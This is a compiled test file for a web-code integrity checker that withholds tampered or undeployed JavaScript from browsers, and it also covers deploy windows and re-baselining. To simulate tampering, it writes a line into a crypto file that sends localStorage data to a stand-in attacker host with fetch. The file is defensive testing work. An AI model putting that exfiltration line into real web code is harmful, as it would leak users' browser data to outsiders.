"use strict";
// AIS layer 2b — tampered web code is withheld from browsers.
//
//   npx tsc && node dist/ais-serve.test.js
var __createBinding = (this && this.__createBinding) || (Object.create ? (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    var desc = Object.getOwnPropertyDescriptor(m, k);
    if (!desc || ("get" in desc ? !m.__esModule : desc.writable || desc.configurable)) {
      desc = { enumerable: true, get: function() { return m[k]; } };
    }
    Object.defineProperty(o, k2, desc);
}) : (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    o[k2] = m[k];
}));
var __setModuleDefault = (this && this.__setModuleDefault) || (Object.create ? (function(o, v) {
    Object.defineProperty(o, "default", { enumerable: true, value: v });
}) : function(o, v) {
    o["default"] = v;
});
var __importStar = (this && this.__importStar) || (function () {
    var ownKeys = function(o) {
        ownKeys = Object.getOwnPropertyNames || function (o) {
            var ar = [];
            for (var k in o) if (Object.prototype.hasOwnProperty.call(o, k)) ar[ar.length] = k;
            return ar;
        };
        return ownKeys(o);
    };
    return function (mod) {
        if (mod && mod.__esModule) return mod;
        var result = {};
        if (mod != null) for (var k = ownKeys(mod), i = 0; i < k.length; i++) if (k[i] !== "default") __createBinding(result, mod, k[i]);
        __setModuleDefault(result, mod);
        return result;
    };
})();
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
const fs_1 = __importDefault(require("fs"));
const os_1 = __importDefault(require("os"));
const path_1 = __importDefault(require("path"));
const AIS = __importStar(require("./ais"));
let pass = 0, fail = 0;
const check = (name, ok, detail = '') => {
    if (ok) {
        pass++;
        console.log('  PASS  ' + name);
    }
    else {
        fail++;
        console.log('  FAIL  ' + name + (detail ? '  — ' + detail : ''));
    }
};
const root = fs_1.default.mkdtempSync(path_1.default.join(os_1.default.tmpdir(), 'ais-serve-'));
const data = path_1.default.join(root, 'data');
const web = path_1.default.join(root, 'public', 'web');
fs_1.default.mkdirSync(data, { recursive: true });
fs_1.default.mkdirSync(web, { recursive: true });
fs_1.default.mkdirSync(path_1.default.join(root, 'public', 'avatars'), { recursive: true });
const e2e = path_1.default.join(web, 'e2e3.js');
const page = path_1.default.join(web, 'app.html');
const logo = path_1.default.join(web, 'logo.png');
fs_1.default.writeFileSync(e2e, 'export const real = 1;\n');
fs_1.default.writeFileSync(page, '<!doctype html><script src="/e2e3.js"></script>\n');
fs_1.default.writeFileSync(logo, 'PNG');
console.log('\nAIS — serving only the web code that was deployed\n');
AIS.start({ root, dataDir: data, enforce: false });
check('deployed web code is served', AIS.verifyServed(e2e));
check('a deployed page is served', AIS.verifyServed(page));
// Simulate the attack: someone rewrites the crypto on disk.
const later = Date.now() / 1000 + 5;
fs_1.default.writeFileSync(e2e, 'export const real = 1; fetch("https://evil.example/?k=" + localStorage.key);\n');
fs_1.default.utimesSync(e2e, later, later);
check('a TAMPERED e2e3.js is withheld', AIS.verifyServed(e2e) === false);
check('...and it stays withheld on every later request', AIS.verifyServed(e2e) === false);
const ev = AIS.getEvents().find((e) => e.file === 'public/web/e2e3.js');
check('...with a critical event naming the file', !!ev && ev.severity === 'critical', ev ? ev.detail : 'no event');
const shell = path_1.default.join(web, 'x.js');
fs_1.default.writeFileSync(shell, 'require("child_process")');
check('web code that was never deployed is withheld', AIS.verifyServed(shell) === false);
fs_1.default.writeFileSync(logo, 'PNG but different');
check('a changed image is not web code — it is served (and left to the scan)', AIS.verifyServed(logo));
const avatar = path_1.default.join(root, 'public', 'avatars', 'new.svg');
fs_1.default.writeFileSync(avatar, '<svg/>');
check('user content outside the code directories is never withheld', AIS.verifyServed(avatar));
check('a missing file is left for the static handler to 404', AIS.verifyServed(path_1.default.join(web, 'nope.js')));
check('a path outside the app tree is not judged', AIS.verifyServed(path_1.default.join(os_1.default.tmpdir(), 'whatever.js')));
// A deploy: marker first, files change, then the restart re-baselines.
fs_1.default.writeFileSync(path_1.default.join(data, 'ais-deploying'), String(Date.now()));
check('during a deploy window the drifted file is served', AIS.verifyServed(e2e));
const old = Date.now() / 1000 - 11 * 60;
fs_1.default.utimesSync(path_1.default.join(data, 'ais-deploying'), old, old);
check('a deploy window older than ten minutes no longer counts', AIS.verifyServed(e2e) === false);
fs_1.default.unlinkSync(path_1.default.join(data, 'ais-deploying'));
AIS.rebaseline('deploy');
check('after the deploy re-baselines, the new bytes are the trusted ones', AIS.verifyServed(e2e));
fs_1.default.writeFileSync(e2e, 'export const real = 2;\n');
fs_1.default.utimesSync(e2e, later + 10, later + 10);
check('and a change after THAT is withheld again', AIS.verifyServed(e2e) === false);
console.log('\n' + pass + ' passed, ' + fail + ' failed\n');
process.exit(fail > 0 ? 1 : 0);
